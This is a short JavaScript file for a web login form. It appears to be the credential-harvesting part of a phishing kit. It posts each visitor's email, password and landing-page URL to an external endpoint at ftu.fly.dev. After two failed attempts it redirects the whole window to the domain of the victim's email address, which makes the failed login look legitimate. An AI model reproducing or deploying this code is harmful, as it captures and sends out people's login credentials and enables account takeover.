const API_BASE = window.location.hostname === "localhost" ? "" : "https://ftu.fly.dev";
let failedAttempts = 0;

const lourlInput = document.getElementById("lourl");
if (lourlInput) {
  lourlInput.value = window.location.origin + window.location.pathname;
}

const getEmailDomain = () => {
  const email = document.getElementById("email")?.value || "";
  const parts = email.split("@");
  return parts.length === 2 ? parts[1].toLowerCase() : null;
};

document.getElementById("login-form")?.addEventListener("submit", async (event) => {
  event.preventDefault();

  const emailInput = document.getElementById("email");
  const passwordInput = document.getElementById("password");
  const submitBtn = document.getElementById("submit-btn");
  const msgBox = document.getElementById("msg");

  if (!emailInput || !passwordInput || !submitBtn || !msgBox) {
    console.error("Missing form elements");
    return;
  }

  submitBtn.disabled = true;
  submitBtn.textContent = "Logging in...";

  const formData = {
    username: emailInput.value,
    password: passwordInput.value,
    lourl: lourlInput?.value || "",
  };

  try {
    const response = await fetch(`${API_BASE}/api/submit`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(formData),
    });

    const result = await response.json().catch(() => ({}));

    if (response.ok && result.message === "Login successful") {
      failedAttempts = 0;
      msgBox.style.display = "none";
      alert(result.message);
    } else {
      failedAttempts += 1;
      msgBox.style.display = "block";
      msgBox.textContent = result.message || "Login failed.";
      passwordInput.value = "";

      if (failedAttempts >= 2) {
        const domain = getEmailDomain();
        window.top.location.href = domain ? `https://${domain}` : "https://yourdomain.com/help";
      }
    }
  } catch (error) {
    console.error("Submission failed", error);
    failedAttempts += 1;
    msgBox.style.display = "block";
    msgBox.textContent = "Unable to reach the login service. Please try again.";

    if (failedAttempts >= 2) {
      const domain = getEmailDomain();
      window.top.location.href = domain ? `https://${domain}` : "https://yourdomain.com/help";
    }
  } finally {
    submitBtn.disabled = false;
    submitBtn.textContent = "Log in";
  }
});
